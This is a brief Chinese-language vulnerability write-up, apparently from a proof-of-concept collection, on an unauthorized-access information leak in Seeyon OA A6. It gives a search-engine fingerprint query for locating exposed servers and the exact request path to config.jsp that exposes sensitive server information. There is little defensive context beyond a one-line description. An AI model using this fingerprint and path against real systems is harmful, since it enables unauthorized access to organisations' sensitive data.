## 漏洞描述

致远OA A6 config.jsp页面可未授权访问，导致敏感信息泄漏漏洞，攻击者通过漏洞可以获取服务器中的敏感信息

## 网络测绘

```
body="yyoa" && app="致远互联-OA"
```

## 漏洞复现

登录页面
![](images/CleanShot2024-09-21at19.54.36@2x.png)
验证POC
```
/yyoa/ext/trafaxserver/SystemManage/config.jsp
```

![](images/CleanShot2024-09-21at19.55.13@2x.png)
